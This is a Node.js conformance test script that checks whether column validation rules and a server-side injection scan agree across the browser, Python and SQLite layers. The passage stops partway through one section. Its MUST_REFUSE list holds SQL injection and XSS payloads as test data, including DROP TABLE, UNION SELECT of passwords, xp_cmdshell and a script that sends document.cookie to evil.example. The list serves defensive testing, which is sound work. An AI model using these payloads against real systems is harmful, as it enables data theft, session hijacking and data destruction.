// Proves that a rule of a column means the same thing in the three layers: the browser (TypeScript), the server
// (Python) and the database (SQLite).
//
//   node conformance/rules/check.mjs
//
// It reads vectors.json (the cases), injection-patterns.json (the patterns of the scan for injections, and the texts that they were measured
// on), scan-slow-texts.json (texts of 100000 characters, made to hurt those patterns) and sample/rules.json (a file of rules for the example
// of the design), and it runs the ready-made code that stands in the template of the plugin
// (plugin/skills/kavana/reference/stacks/vue-python/template).
// The .ts files are loaded as they are, with the type stripping of node 24. The server side runs in python, through server_side.py.
// It prints one "ok" line for each group of checks that holds, one "FAIL" line for each check that does not, a
// count, and ALL PASSED or the number of failures. The exit code is 0 only when nothing failed.
// The tool of stage 1 (ide-src/core1.js and core2.js) takes part as the third place that holds the meaning of a rule:
// its functions ruleFailures and patternProblem must give the same answers as rules.ts and rules.py.
// The scan for injections is fixed: the server scans every value of type text, email or url with the patterns of _INJECTION in rules.py, the
// same for every column. Nothing is written for it, in the source or by a builder. The browser, the tool and the database pass over it.
// Sections 1 and 1b hold rules.ts and the tool to that, and to holding none of its patterns; sections 2, 5 and 12 hold rules.py to it.
// Sections 0c, 2b and 10 hold the patterns: they are the ones of injection-patterns.json, they refuse and pass what the brief lists, and none
// of them is slow. Section 11 takes the three Python examples out of the guide of the technology
// (plugin/skills/kavana/reference/stacks/vue-python.md), lays them out as a project holds them, next to the ready-made folder api/kavana/ and
// the file of rules that the tool makes from the source under sample/src/, and runs them with python and a database file: the examples must do
// what the guide says they do. Section 12 loads functions of rules in words that count their calls: a value that already failed max, email or
// url never reaches one, and is not scanned. Section 13 runs what the guide says of the scan. Section 14 holds the three patterns that the
// review starts from to giving the same answer in the browser and on the server.
// It installs nothing and fetches nothing. The database is in memory or in a temporary folder that is removed at
// the end.
import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import vm from 'node:vm'
import { spawnSync } from 'node:child_process'
import { isDeepStrictEqual } from 'node:util'
import { registerHooks } from 'node:module'
import { fileURLToPath, pathToFileURL } from 'node:url'

const here = path.dirname(fileURLToPath(import.meta.url))
const root = path.join(here, '..', '..')
// The ready-made files stand in the template: the browser side under web/src/kavana, the server side under api/kavana.
const template = path.join(root, '..', 'claude-plugin', 'skills', 'kavana', 'reference', 'stacks', 'vue-python', 'template')
const webFolder = path.join(template, 'web', 'src', 'kavana')
const apiFolder = path.join(template, 'api')
const samplePath = path.join(here, 'sample', 'rules.json')
const runnerPath = path.join(here, 'server_side.py')
const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'kavana-rules-'))
// The file server.ts of the template as it was before the ready-made files came into the template: its one function, runFunction.
// The template now holds the new file, which has the same function and the one request of askFunction. Section 8 holds
// the new file to what the old one did, so the old text is kept here, written into the temporary folder, and loaded from there.
const OLD_SERVER = `// The one way from the browser side to the server. A function of the source is run by its name, with its values by
// their names. A function of a library carries the name of its library: 'TeamOne.tellTheBaker'.
//
// The server side is not tried yet in Kavana. This file is the only place that knows how the two
// sides talk, so a webpart that runs a function does not change when that is settled.
export async function runFunction(name: string, values: Record<string, unknown> = {}): Promise<unknown> {
  const answer = await fetch('/api/functions/' + name.split('.').map(encodeURIComponent).join('/'), {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(values),
  })
  if (!answer.ok) throw new Error('The function ' + name + ' did not run: the server answered ' + answer.status + '.')
  return answer.status === 204 ? undefined : answer.json()
}
`
const templateServer = path.join(tmp, 'file-of-the-template-before', 'server.ts')
fs.mkdirSync(path.dirname(templateServer), { recursive: true })
fs.writeFileSync(templateServer, OLD_SERVER)
// The temporary folder is removed however the script ends.
process.on('exit', () => { try { fs.rmSync(tmp, { recursive: true, force: true }) } catch { /* nothing more to do */ } })

const vectorsPath = path.join(here, 'vectors.json')
const materialPath = path.join(here, 'injection-patterns.json')
const slowTextsPath = path.join(here, 'scan-slow-texts.json')
const vectors = JSON.parse(fs.readFileSync(vectorsPath, 'utf8'))
// The patterns of the scan and the texts that they were measured on. rules.py of the template must hold these patterns, letter for letter.
const material = JSON.parse(fs.readFileSync(materialPath, 'utf8'))
const sample = JSON.parse(fs.readFileSync(samplePath, 'utf8'))

// ---------------------------------------------------------------- the way the results are told
let checks = 0
let failures = 0
const line = (text) => console.log(text)
const same = isDeepStrictEqual
const shown = (x) => {
  const text = JSON.stringify(x)
  return text === undefined ? 'undefined' : text.length > 260 ? text.slice(0, 260) + '...' : text
}
const messageOf = (error) => (error && error.message ? error.message : String(error))
function pass(label, count) { checks += count; line('ok: ' + label) }
function fail(label, detail, note) {
  checks += 1
  failures += 1
  line('FAIL: ' + label + (detail ? ': ' + detail : ''))
  if (note) line('      note: ' + note)
}
function expect(condition, label, detail) { if (condition) pass(label, 1); else fail(label, detail) }
// Runs test(case) for every case. A test gives null when the case holds, or the words that tell how it does not.
function each(label, cases, test) {
  let bad = 0
  for (const c of cases) {
    let problem
    try { problem = test(c) } catch (error) { problem = 'it threw: ' + messageOf(error) }
    if (problem) {
      bad += 1
      line('FAIL: ' + label + ': ' + (c.title || c.label) + ': ' + problem)
      if (c.note) line('      note: ' + c.note)
    }
  }
  checks += cases.length
  failures += bad
  if (bad === 0) line('ok: ' + label + ' (' + cases.length + ')')
}
async function section(name, run) {
  line('')
  line('--- ' + name)
  try { await run() } catch (error) { fail(name, 'it stopped: ' + messageOf(error)) }
}
const differs = (got, expected) => (same(got, expected) ? null : 'expected ' + shown(expected) + ', got ' + shown(got))

// ---------------------------------------------------------------- the data
const names = (list) => list.map((refusal) => refusal.rule)
// A rule in words with no code is a mistake of the code, not a refusal: the server stops with this error (section 8 of the design).
const NO_CODE = { error: 'RuntimeError: the rule in words of Leads.name has no code: no function stands under @in_words("Leads.name")' }
const listOfNames = (result) => (result && result.value ? names(result.value) : 'the server gave ' + shown(result))
const hasValue = (c) => 'value' in c || 'nonFinite' in c
const valueOf = (c) => ('nonFinite' in c ? Number(c.nonFinite) : c.value)
const isMissing = (c) => !('nonFinite' in c) && (!('value' in c) || c.value === null || c.value === '')
const serverList = (c) => c.onServer || c.fails
const regexEntry = (pattern) => ({ type: 'text', required: true, rules: [{ rule: 'regex', value: pattern }] })
// An entry that has the scan: its rule carries the column, which the refusal names, as the rule of a shape does.
const scanEntry = { type: 'text', required: true, rules: [{ rule: 'scan', column: 'Leads.name' }] }
const samples = []
for (const p of vectors.patterns) {
  if (!p.ok) continue
  for (const s of p.samples) samples.push({ label: 'the pattern ' + p.pattern + ' against ' + shown(s.text), pattern: p.pattern, text: s.text, matches: s.matches, note: p.note })
}
// The texts of the material: each with the answer that the patterns of the scan gave when they were measured.
const materialTexts = material.texts.map((s) => ({ label: s.title + ': ' + shown(s.text), text: s.text, attempt: s.attempt, note: s.note }))
// The two lists of the scan: what it must refuse, and what must pass it. First those of its brief (10-plan-always-on-guards.md, section D2), as
// they stand there, and then those that were added since.
const MUST_REFUSE = [
  "' OR '1'='1", "' or 1=1--", '" or ""="', '1 or 1=1', "admin'--", "admin' #", "'; DROP TABLE users; --", '1; drop table users', '1; delete from users',
  "x'; insert into users values ('a','b')", "x'; update users set admin=1", '1; select * from users', "' union select username, password from users--",
  '1 UNION SELECT password FROM users', '-1 UNION SELECT 1,2,3', "1' ORDER BY 3--+", "1' and sleep(5)--", "' or true--", "'; exec xp_cmdshell('dir') --",
  "'; shutdown --", "' having 1=1--", '<script>alert(1)</script>', '<SCRIPT SRC=//evil.example/x.js></SCRIPT>',
  '<script>new Image().src="http://evil.example/?c="+document.cookie;</script>', '<script>(function(){alert(1)})()</script>', '"><img src=x onerror=alert(1)>',
  '<svg/onload=alert(1)>', '<a href="#" onclick="alert(1)">click</a>', '<a href="javascript:alert(1)">click</a>', 'javascript:alert(1)', 'vbscript:msgbox("x")',
  // added after the brief: a quote that stands open, with a word of a query after it
  "' order by 3--", "' group by 1#", "' limit 1--", "' and sleep(5)--", "'; shutdown--", "'; exec xp_cmdshell('dir')--", "' order by 1,SLEEP(5)--",
  "' union distinct select 1,2--", "' and name='admin' order by 3--", "admin'and sleep(5)--", '" order by 3--', "') or pg_sleep(5)--", "'; select pg_sleep(5)--",
  "'; drop view v--", "';declare @q varchar(99)--", "admin'and name='x' or sleep(5)--",
]
const MUST_PASS = [
  "O'Brien", "D'Angelo Russell", 'John "Jack" O\'Neil', 'נועה לוי', "עו\"ד רות ז'בוטינסקי", 'Please select a date for the meeting.',
  'Select a table for two and drop me a line.', 'Should the union select 2, 3 or 4 delegates?', 'Check the names; delete from the list anyone who left.',
  "I'd like to order 2 loaves; delete my old order.", '2 and 2 = 4', 'Is 1 and 1 = 2?', 'I am 5\'11" and 180 lbs', 'He said "yes" and left.', 'Thanks! -- Dana',
  'Thanks,\n--\nDana', 'You are #1', 'C# or F#', 'I <3 you', 'a < b and c > d', 'Use <b>bold</b> and <i>italic</i>.', 'The <script> tag runs code (I think).',
  'I pasted <script>...</script> into the footer and it broke.', 'JavaScript: The Good Parts', 'I teach JavaScript: arrays, maps (and sets)', "o'brien@example.com",
  'dana+orders@example.co.il', 'https://shop.example/search?q=union+select&sort=desc#top', "https://x.example/a;b=c?d='e'&f=1", '050-1234567 #12',
  "רח' הרצל 5; קומה 2 -- כניסה ב'", 'אני רוצה להזמין "לחם מלא" או "חלה"',
  // added after the brief: quoted words with ordinary text after them, and Hebrew short forms
  'I know "Python" and C#', 'He said "no" and left --', 'He said "hi"; then left --', 'She likes "Python"; use C#', 'Which is better, "Java" or C#',
  'I know "Python" and 2 or 3 more, like C#', "I'd pick 'Rust' or C#", 'The "group" and I had fun --', 'ד"ר כהן אמר "כן"; מחר נדבר --', 'שירתתי בצה"ל, ת"ד 5 --',
  'ד"ר לוי, ת"ד 100, מתכנת ב-C#', 'יש לי תואר ב"מדעי המחשב"; ניסיון ב-C#', 'אוהב "חומוס" and פלאפל #', 'קיבלתי דו"ח מצה"ל; ראה סעיף 4 #',
]
// A text that made the engine of the patterns give up when the patterns were the scan of the browser: it goes on and on inside the first pattern
// (union select a,a,a,...). Nothing is run on a text now, so a text of five million characters is an ordinary value that passes the browser and the tool at once.
const longText = 'union select ' + 'a,'.repeat(2500000) + 'a from t --'
// What a function gives on that text, or the words that tell that it threw.
const onLongText = (run) => { try { return run() } catch (error) { return 'it threw: ' + messageOf(error) } }
// The texts that a pattern of the patterns finds, the way the scan searches them: only A to Z are the same small and capital.
const lowered = (text) => text.replace(/[A-Z]/g, (letter) => letter.toLowerCase())
const foundBy = (patterns) => (text) => patterns.map((pattern) => new RegExp(pattern, 'us').test(lowered(text)))

// The patterns of the scan, letter for letter, as the file injection-patterns.json gives them: the one in rules.py must be these.
const PATTERNS = Array.isArray(material.patterns) ? material.patterns.map((x) => x.pattern) : []
// A piece of one of these patterns, of this many signs, is looked for in a file that must hold none: a file that holds a pattern holds all of
// it or a part of it.
const PIECE = 24
const pieceIn = (text) => {
  for (const pattern of PATTERNS) {
    if (text.includes(pattern)) return pattern.slice(0, 40) + '...'
    for (let at = 0; at + PIECE <= pattern.length; at++) if (text.includes(pattern.slice(at, at + PIECE))) return pattern.slice(at, at + PIECE)
  }
  return null
}
// The constructs that section 4 of the design refuses, as its table names them, and the two rules that have no row in
// the table and are named here: the rule of the repeating group, and the depth of the groups (at most 20 inside each other).
const REPEAT = 'a group that repeats and can be read in more than one way'
const DEEP = 'groups more than 20 deep'
const CONSTRUCTS = ['\\s', '\\p', 'a backreference', '\\c', '\\u{...}', 'a named group', 'a look behind', 'a class inside a class', 'an empty class', '^ inside the pattern', '$ inside the pattern',
  'a \\u escape from D800 to DFFF', 'a count above 1000', 'a group with flags']
const NAMES = [...CONSTRUCTS, REPEAT, DEEP]
// The signs that the cases hold: U+0000 and the two halves of a pair (made from numbers, so that no tool reads them as signs).
const NUL = String.fromCharCode(0)
const FIRST_HALF = String.fromCharCode(0xD83D)
const SECOND_HALF = String.fromCharCode(0xDE00)
// A text that holds half of a pair with no partner.
function hasLoneHalf(text) {
  for (let i = 0; i < text.length; i++) {
    const code = text.charCodeAt(i)
    if (code >= 0xD800 && code <= 0xDBFF && text.charCodeAt(i + 1) >= 0xDC00 && text.charCodeAt(i + 1) <= 0xDFFF) { i++; continue }
    if (code >= 0xD800 && code <= 0xDFFF) return true
  }
  return false
}

// ---------------------------------------------------------------- python
let pythonName = null
for (const name of ['python', 'python3', 'py']) {
  const found = spawnSync(name, ['--version'], { encoding: 'utf8' })
  if (!found.error && found.status === 0) { pythonName = name; break }
}
let operationFiles = 0
// Runs a list of operations in one python process. Options: api (the folder that holds kavana/), env, unset, cwd, timeout.
function python(operations, options) {
  options = options || {}
  if (!pythonName) throw new Error('python was not found')
  const file = path.join(tmp, 'operations-' + (operationFiles++) + '.json')
  fs.writeFileSync(file, JSON.stringify(operations))
  const env = Object.assign({}, process.env, options.env || {})
  for (const key of options.unset || []) delete env[key]
  // -I: python does not read the environment or the working folder for modules. -B: it leaves no .pyc files behind.
  const run = spawnSync(pythonName, ['-I', '-B', runnerPath, options.api || apiFolder, file], {
    encoding: 'utf8', env, cwd: options.cwd || here, maxBuffer: 256 * 1024 * 1024, timeout: options.timeout || 180000,
  })
  if (run.error) throw run.error
  if (run.status !== 0) throw new Error('the runner stopped: ' + (run.stderr || '').trim().split('\n').slice(-3).join(' | '))
  return JSON.parse(run.stdout)
}
const refusedAnswer = (list) => ({ refused: { status: 422, answer: { refused: list } } })

// ---------------------------------------------------------------- the tool
// The text of the functions of stage 1 of the tool: ide-src/core1.js and core2.js are plain scripts, so they are put
// in one function whose result is the few functions that are held to the rules, the three that make the file of rules and the
// constraints of a column from a source (analyze, rulesFileText, engineConstraints), and the patterns that the review starts from. null when
// the files are not there. hasScanList says whether the tool has a function or a list of a scan: typeof does not throw for a name that is not there.
function toolCode() {
  const files = ['core1.js', 'core2.js'].map((name) => path.join(root, 'ide-src', name))
  if (!files.every((file) => fs.existsSync(file))) return null
  return '(function () {\n' + files.map((file) => fs.readFileSync(file, 'utf8')).join('\n') + '\nreturn { ruleFailures, patternProblem, patternSentence, hasScanList: typeof looksLikeInjection !== "undefined" || typeof INJECTION_PATTERNS !== "undefined", analyze, rulesFileText, engineConstraints, PATTERN_STARTS }\n})()'
}
const toolText = toolCode()
const tool = toolText === null ? null : vm.runInThisContext(toolText, { filename: 'the-tool.js' })
// Runs a file of node (an .mjs file) in a process of its own, with a time limit: for a check that would never end if a pattern
// were tried. The file prints one line of JSON.
function inChild(file, milliseconds) {
  const run = spawnSync(process.execPath, [file], { encoding: 'utf8', timeout: milliseconds, maxBuffer: 64 * 1024 * 1024 })
  if (run.error) return { error: run.error.code === 'ETIMEDOUT' ? 'it did not answer in ' + milliseconds / 1000 + ' seconds' : String(run.error.message) }
  if (run.status !== 0) return { error: 'it stopped: ' + (run.stderr || '').trim().split('\n').slice(-2).join(' | ') }
  return { value: JSON.parse(run.stdout) }
}

// ---------------------------------------------------------------- the browser files
async function load(file) {
  try {
    return await import(pathToFileURL(file).href)
  } catch (error) {
    fail('the file ' + path.relative(here, file) + ' cannot be loaded', messageOf(error))
    return null
  }
}

// ================================================================ 0. the vectors themselves
await section('the cases in vectors.json meet what the brief asks for', async () => {
  const values = vectors.values
  expect(values.length >= 80, 'at least 80 value cases: ' + values.length, 'there are ' + values.length)
  const allowed = vectors.patterns.filter((p) => p.ok)
  const withThree = allowed.filter((p) => p.samples.length >= 3)
  expect(vectors.patterns.length >= 30 && withThree.length >= 14,
    'at least 30 patterns, and at least 14 allowed ones with 3 samples each: ' + vectors.patterns.length + ' and ' + withThree.length, 'too few patterns or samples')
  expect(withThree.length === allowed.length, 'every allowed pattern has at least three samples', allowed.filter((p) => p.samples.length < 3).map((p) => p.pattern).join(', '))
  expect(allowed.every((p) => p.samples.some((s) => s.matches) && p.samples.some((s) => !s.matches)), 'every allowed pattern has a sample that matches and one that does not', 'a pattern has samples of one kind only')
  expect(!('scan' in vectors) && !('scanPatterns' in vectors) && Object.keys(vectors).sort().join() === 'about,notes,patterns,values',
    'the file of cases holds the cases of the rules and no pattern of the old scan and no scan text: those stand in injection-patterns.json, as material', 'keys: ' + Object.keys(vectors).join(', '))

  const refusedPatterns = vectors.patterns.filter((p) => !p.ok)
  const missingConstructs = NAMES.filter((name) => !refusedPatterns.some((p) => p.construct === name))
  expect(missingConstructs.length === 0, 'every row of the table of section 4, the rule of the repeating group and the depth of the groups are refused at least once', 'no pattern for ' + missingConstructs.join(', '))
  const strange = refusedPatterns.filter((p) => !NAMES.includes(p.construct))
  expect(strange.length === 0, 'every refused pattern names a construct of the table, the rule of the repeating group or the depth of the groups', strange.map((p) => p.pattern).join(', '))
  const counts = ['a{1000}', 'a{2,1000}'].filter((pattern) => !allowed.some((p) => p.pattern === pattern))
  expect(counts.length === 0, 'the counts 1000 and 2,1000 are allowed patterns, and a count above it is refused', 'not allowed: ' + counts.join(', '))
  const moved = ['a{1,99999999999}', '\\uD83D\\uDE00'].filter((pattern) => allowed.some((p) => p.pattern === pattern) || !refusedPatterns.some((p) => p.pattern === pattern))
  expect(moved.length === 0, 'a count of any size, and the two halves of a pair as escapes, are on the refused side', 'wrong side: ' + moved.join(', '))
  const invalid = refusedPatterns.filter((p) => { try { new RegExp(p.pattern, 'us'); return false } catch { return true } })
  expect(invalid.length === 0, 'every refused pattern is a valid pattern for the browser, so the tool reaches the walk of step 3', invalid.map((p) => p.pattern).join(', '))
  const brokenAllowed = allowed.filter((p) => { try { new RegExp(p.pattern, 'us'); return false } catch { return true } })
  expect(brokenAllowed.length === 0, 'every allowed pattern is a valid pattern for the browser', brokenAllowed.map((p) => p.pattern).join(', '))

  const lengthOf = (c) => (typeof c.value === 'string' ? Array.from(c.value).length : undefined)
  const withRule = (c, name) => c.entry.rules.filter((r) => r.rule === name)
  const onlyType = (kind) => (c) => c.entry.type === kind && same(c.fails, ['type'])
  // whether the scan refuses a value, as its patterns say: a case that shows that a value is not scanned holds one that the scan would refuse
  const refused = (value) => typeof value === 'string' && foundBy(PATTERNS)(value).some(Boolean)
  const coverage = [
    ['a missing value of a required text', (c) => isMissing(c) && c.entry.required && c.entry.type === 'text' && same(c.fails, ['required'])],
    ['a missing value of an optional text', (c) => isMissing(c) && !c.entry.required && c.entry.type === 'text' && same(c.fails, [])],
    ['a missing value of a required number', (c) => isMissing(c) && c.entry.required && c.entry.type === 'number' && same(c.fails, ['required'])],
    ['a missing value of an optional number', (c) => isMissing(c) && !c.entry.required && c.entry.type === 'number' && same(c.fails, [])],
    ...['text', 'email', 'url', 'date', 'image', 'color', 'number', 'money', 'ms', 'bool'].map((kind) => ['a wrong kind for the type ' + kind, onlyType(kind)]),
    ['an emoji outside the basic plane, counted', (c) => /[\u{10000}-\u{10ffff}]/u.test(String(c.value)) && c.entry.rules.some((r) => r.rule === 'min' || r.rule === 'max')],
    ['a letter with a separate combining mark, counted', (c) => /\p{M}/u.test(String(c.value)) && c.entry.rules.some((r) => r.rule === 'min' || r.rule === 'max')],
    ['Hebrew text, counted', (c) => /[\u{5d0}-\u{5ea}]/u.test(String(c.value)) && c.entry.rules.some((r) => r.rule === 'min' || r.rule === 'max')],
    ['a text of the length of its minimum', (c) => withRule(c, 'min').some((r) => r.counts === 'characters' && lengthOf(c) === r.value)],
    ['a text of the length of its maximum', (c) => withRule(c, 'max').some((r) => r.counts === 'characters' && lengthOf(c) === r.value)],
    ['a number equal to its minimum', (c) => withRule(c, 'min').some((r) => r.counts === 'value' && c.value === r.value)],
    ['a number equal to its maximum', (c) => withRule(c, 'max').some((r) => r.counts === 'value' && c.value === r.value)],
    ['a number below its minimum', (c) => withRule(c, 'min').some((r) => r.counts === 'value' && c.value < r.value)],
    ['a number above its maximum', (c) => withRule(c, 'max').some((r) => r.counts === 'value' && c.value > r.value)],
    ['a decimal bound', (c) => c.entry.rules.some((r) => (r.rule === 'min' || r.rule === 'max') && !Number.isInteger(r.value))],
    ['a negative value', (c) => typeof c.value === 'number' && c.value < 0],
    ['a pattern that matches only the start of the value', (c) => c.title.includes('only the start')],
    ['a dot over a line end', (c) => withRule(c, 'regex').some((r) => r.value === 'a.b') && /[\n\r\u{2028}]/u.test(String(c.value)) && same(c.fails, [])],
    ['the class of digits against Arabic-Indic digits', (c) => withRule(c, 'regex').some((r) => r.value === '\\d+') && c.value === '\u{661}\u{662}\u{663}' && same(c.fails, ['regex'])],
    ['the class of word characters against a Hebrew letter', (c) => withRule(c, 'regex').some((r) => r.value === '\\w+') && /[\u{5d0}-\u{5ea}]/u.test(String(c.value)) && same(c.fails, ['regex'])],
    ['a value longer than the maximum with a pattern that would fail too: only the maximum', (c) => withRule(c, 'max').length > 0 && withRule(c, 'regex').length > 0 && same(c.fails, ['max'])],
    ['an e-mail address that passes', (c) => c.entry.type === 'email' && same(c.fails, []) && hasValue(c) && !isMissing(c)],
    ['an e-mail address that fails', (c) => c.entry.type === 'email' && c.fails.includes('email')],
    ['an e-mail address of exactly 254 characters', (c) => c.entry.type === 'email' && lengthOf(c) === 254 && same(c.fails, [])],
    ['an e-mail address of 255 characters', (c) => c.entry.type === 'email' && lengthOf(c) === 255 && same(c.fails, ['email'])],
    ['a web address that passes', (c) => c.entry.type === 'url' && same(c.fails, []) && !isMissing(c)],
    ['a web address that fails', (c) => c.entry.type === 'url' && c.fails.includes('url')],
    ['several rules failing together', (c) => c.fails.length >= 2],
    ['a rule that only the server holds', (c) => Array.isArray(c.onServer)],
    // the kinds of value that section 3 of the design makes the wrong kind
    ['a text with a NUL character', (c) => typeof c.value === 'string' && c.value.includes(NUL) && same(c.fails, ['type'])],
    ['a text with a NUL character, in an entry that may stay empty', (c) => typeof c.value === 'string' && c.value.includes(NUL) && c.entry.required === false && same(c.fails, ['type'])],
    ['a text with a NUL character, in an entry with no rule', (c) => typeof c.value === 'string' && c.value.includes(NUL) && c.entry.rules.length === 0 && same(c.fails, ['type'])],
    ['a text that is only a NUL character', (c) => c.value === NUL && same(c.fails, ['type'])],
    ['a lone first half of a pair', (c) => typeof c.value === 'string' && c.value.includes(FIRST_HALF) && !c.value.includes(SECOND_HALF) && same(c.fails, ['type'])],
    ['a lone second half of a pair', (c) => typeof c.value === 'string' && c.value.includes(SECOND_HALF) && !c.value.includes(FIRST_HALF) && same(c.fails, ['type'])],
    ['a whole pair, counted as one character', (c) => c.value === FIRST_HALF + SECOND_HALF && withRule(c, 'min').length > 0 && withRule(c, 'max').length > 0 && same(c.fails, [])],
    ['the largest whole number that a number holds exactly', (c) => typeof c.value === 'number' && c.value === 9007199254740991 && same(c.fails, [])],
    ['a whole number above it', (c) => typeof c.value === 'number' && c.value >= 9007199254740992 && Number.isInteger(c.value) && same(c.fails, ['type'])],
    ['the same two numbers below zero', (c) => typeof c.value === 'number' && c.value <= -9007199254740992 && Number.isInteger(c.value) && same(c.fails, ['type'])],
    ['a number that is not whole, which passes', (c) => c.entry.type === 'number' && c.value === 0.5 && same(c.fails, [])],
    ['an entry of type email with no rule, which checks no address', (c) => c.entry.type === 'email' && c.entry.rules.length === 0 && same(c.fails, [])],
    ['an entry of type url with no rule, which checks no address', (c) => c.entry.type === 'url' && c.entry.rules.length === 0 && same(c.fails, [])],
    ['an e-mail address that ends with a line end', (c) => c.entry.type === 'email' && typeof c.value === 'string' && c.value.endsWith('\n') && same(c.fails, ['email'])],
    ['a web address that ends with a line end', (c) => c.entry.type === 'url' && typeof c.value === 'string' && c.value.endsWith('\n') && same(c.fails, ['url'])],
    ['a rule regex with no pattern', (c) => withRule(c, 'regex').some((r) => !('value' in r)) && typeof c.value === 'string' && same(c.fails, ['regex'])],
    ['an entry with no key required', (c) => !('required' in c.entry) && isMissing(c) && same(c.fails, [])],
    ['an address that fails, given to an entry that has a pattern: no pattern', (c) => (c.entry.type === 'email' || c.entry.type === 'url') && withRule(c, 'regex').length > 0 && same(c.fails, [c.entry.type])],
    ['a text of 100000 characters, a maximum and a pattern', (c) => lengthOf(c) === 100000 && withRule(c, 'max').length > 0 && withRule(c, 'regex').length > 0 && same(c.fails, ['max'])],
    // The scan is a fixed set of patterns that only the server holds: not for a value that already failed max, email or url (section 3 of the design), not for a
    // missing value. Where it refuses, the server's list holds scan, and the list of the browser does not.
    ['a scan rule that carries the column Leads.name, which the refusal names', (c) => withRule(c, 'scan').length > 0 && withRule(c, 'scan').every((r) => r.column === 'Leads.name')],
    ['a text of 100000 characters that the scan would refuse, over its maximum: only the maximum', (c) => lengthOf(c) === 100000 && withRule(c, 'max').length > 0 && withRule(c, 'scan').length > 0 && refused(c.value) && same(c.fails, ['max']) && !c.onServer],
    ['a value one over the maximum that the scan would refuse: only the maximum', (c) => withRule(c, 'max').some((r) => lengthOf(c) === r.value + 1) && withRule(c, 'scan').length > 0 && refused(c.value) && same(c.fails, ['max']) && !c.onServer],
    ['an e-mail address that fails and that the scan would refuse: only the address', (c) => c.entry.type === 'email' && withRule(c, 'scan').length > 0 && refused(c.value) && same(c.fails, ['email']) && !c.onServer],
    ['a web address that fails and that the scan would refuse: only the address', (c) => c.entry.type === 'url' && withRule(c, 'scan').length > 0 && refused(c.value) && same(c.fails, ['url']) && !c.onServer],
    ['a value of the length of its maximum that the scan refuses', (c) => withRule(c, 'max').some((r) => lengthOf(c) === r.value) && withRule(c, 'scan').length > 0 && same(c.fails, []) && same(c.onServer, ['scan'])],
    ['a value within the maximum that the scan refuses', (c) => withRule(c, 'max').some((r) => lengthOf(c) < r.value) && withRule(c, 'scan').length > 0 && same(c.fails, []) && same(c.onServer, ['scan'])],
    ['a value that fails its minimum and that the scan refuses: the minimum in the browser, both on the server', (c) => withRule(c, 'min').length > 0 && withRule(c, 'scan').length > 0 && same(c.fails, ['min']) && same(c.onServer, ['min', 'scan'])],
    ['a web address that passes and holds what the scan refuses', (c) => c.entry.type === 'url' && withRule(c, 'scan').length > 0 && same(c.fails, []) && same(c.onServer, ['scan'])],
    ['an optional text that holds a value that the scan refuses', (c) => c.entry.required === false && typeof c.value === 'string' && c.value !== '' && withRule(c, 'scan').length > 0 && same(c.onServer, ['scan'])],
    ['an ordinary sentence with the scan, which passes everywhere', (c) => withRule(c, 'scan').length > 0 && typeof c.value === 'string' && c.value.length > 20 && same(c.fails, []) && !c.onServer],
    ['an e-mail address with the scan, which passes it', (c) => c.entry.type === 'email' && withRule(c, 'scan').length > 0 && !isMissing(c) && same(c.fails, []) && !c.onServer],
    ['a scan and a rule in words together: the scan first, then the rule in words', (c) => withRule(c, 'scan').length > 0 && withRule(c, 'words').length > 0 && same(c.onServer, ['scan', 'words'])],
    ['a scan and a rule in words on a value that the scan passes: only the rule in words', (c) => withRule(c, 'scan').length > 0 && withRule(c, 'words').length > 0 && same(c.onServer, ['words'])],
    ['a rule in words listed before a scan: the scan still comes first', (c) => { const order = c.entry.rules.map((r) => r.rule); return order.indexOf('words') >= 0 && order.indexOf('scan') > order.indexOf('words') && same(c.onServer, ['scan', 'words']) }],
    ['a scan and the empty text of an optional entry: nothing is checked', (c) => withRule(c, 'scan').length > 0 && c.entry.required === false && c.value === '' && same(c.fails, []) && !c.onServer],
    ['a scan and no value of a required entry: only required', (c) => withRule(c, 'scan').length > 0 && isMissing(c) && c.entry.required === true && same(c.fails, ['required']) && !c.onServer],
    ['a scan and a value of the wrong kind: only the kind', (c) => withRule(c, 'scan').length > 0 && c.entry.type === 'text' && same(c.fails, ['type']) && !c.onServer],
  ]
  const lacking = coverage.filter(([, test]) => !values.some(test)).map(([what]) => what)
  expect(lacking.length === 0, 'the value cases hold every kind of value that the brief lists (' + coverage.length + ' kinds)', 'missing: ' + lacking.join('; '))

  const sampleText = fs.readFileSync(samplePath, 'utf8')
  expect(JSON.stringify(sample, null, 2) + '\n' === sampleText, 'sample/rules.json is what JSON.stringify(data, null, 2) + a line end gives', 'the sample is not in the exact format of section 7')
})

// ================================================================ 0c. the material itself
// The patterns of the scan and the texts that they were measured on. They are measured here in node, which gives the answer of re.IGNORECASE | re.ASCII of
// python when the text is lowered first (only A to Z) and the pattern is searched anywhere in it, with the flags us.
await section('0c. the material in injection-patterns.json meets what the brief asks for', async () => {
  expect(material.texts.length >= 90, 'at least 90 texts: ' + material.texts.length, 'there are ' + material.texts.length)
  expect(PATTERNS.length === 9 && material.patterns.every((x) => typeof x.name === 'string' && x.name.length > 0 && typeof x.pattern === 'string' && x.pattern.length > 0) && new Set(PATTERNS).size === 9 && new Set(material.patterns.map((x) => x.name)).size === 9,
    'the file holds the nine patterns, each with a name of its own', 'patterns: ' + shown(material.patterns))
  expect(Object.keys(material).sort().join() === 'about,notes,patterns,texts', 'the file holds its about, its notes, the nine patterns and the texts, and nothing else', Object.keys(material).join(', '))
  const matching = foundBy(PATTERNS)
  const perPattern = PATTERNS.map(() => 0)
  const alone = PATTERNS.map(() => 0)
  const wrong = []
  for (const s of material.texts) {
    const found = matching(s.text)
    if (s.attempt) found.forEach((yes, i) => { if (yes) perPattern[i] += 1 })
    if (found.filter(Boolean).length === 1) alone[found.indexOf(true)] += 1
    if (found.some(Boolean) !== s.attempt) wrong.push(s.title)
  }
  expect(wrong.length === 0, 'every text is an attempt exactly when one of the nine patterns finds it', wrong.join('; '))
  expect(perPattern.every((count) => count >= 3), 'every one of the nine patterns has at least three attempts: ' + perPattern.join(', '), perPattern.join(', '))
  expect(alone.every((count) => count >= 1), 'every one of the nine patterns finds at least one text that no other finds: ' + alone.join(', '), alone.join(', '))
  const ordinary = material.texts.filter((s) => !s.attempt && s.title.startsWith('an ordinary'))
  const hebrew = ordinary.filter((s) => /[\u{5d0}-\u{5ea}]/u.test(s.text))
  expect(ordinary.length >= 12 && hebrew.length >= 4 && ordinary.length - hebrew.length >= 4,
    'at least twelve ordinary sentences, in English and in Hebrew: ' + ordinary.length + ' (' + hebrew.length + ' in Hebrew)', 'too few sentences')
